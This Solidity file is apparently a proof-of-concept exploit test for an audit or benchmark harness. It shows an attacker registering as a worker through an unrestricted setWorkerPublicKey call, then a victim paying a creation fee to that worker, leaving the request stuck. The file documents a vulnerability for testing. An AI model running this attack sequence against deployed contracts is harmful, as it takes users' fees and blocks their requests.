// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_467_L00_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant VICTIM = address(0xB0B);
    uint256 constant COST = 100e18;

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundVictim() internal {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _findNewWorker(address[] memory before) internal view returns (address) {
        address[] memory after_ = blueprint.getWorkerAddresses();
        for (uint256 i = 0; i < after_.length; i++) {
            bool found = false;
            for (uint256 j = 0; j < before.length; j++) {
                if (after_[i] == before[j]) {
                    found = true;
                    break;
                }
            }
            if (!found) return after_[i];
        }
        return address(0);
    }

    function _deploymentStatus(bytes32 requestID) internal view returns (uint8 status, address worker) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (status, worker) = abi.decode(ret, (uint8, address));
    }

    function exploit() internal override {
        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        _setupPayment();
        _fundVictim();

        address[] memory workersBefore = blueprint.getWorkerAddresses();

        // Attacker registers as a worker via unrestricted setWorkerPublicKey.
        bytes memory data = abi.encodeWithSignature("setWorkerPublicKey(bytes)", hex"deadbeef");
        bool ok = _bypass("unrestrictedSetWorkerPublicKey", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        address maliciousWorker = _findNewWorker(workersBefore);
        assertTrue(maliciousWorker != address(0), "no new worker registered");
        assertEq(
            keccak256(blueprint.getWorkerPublicKey(maliciousWorker)),
            keccak256(hex"deadbeef"),
            "malicious worker public key not stored"
        );

        // Victim selects the malicious worker as private worker and pays the creation fee.
        uint256 balBefore = mockToken.balanceOf(VICTIM);
        vm.prank(VICTIM);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId, "base64Proposal", maliciousWorker, "serverURL", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(VICTIM);

        assertEq(balBefore - balAfter, COST, "victim did not pay creation fee");

        (uint8 status, address worker) = _deploymentStatus(requestID);
        assertEq(worker, maliciousWorker, "request not assigned to malicious worker");
        assertEq(status, 2, "request not stuck in Pickup");

        assertEq(blueprint.getDeploymentProof(requestID), "", "unexpected proof submitted");
    }
}
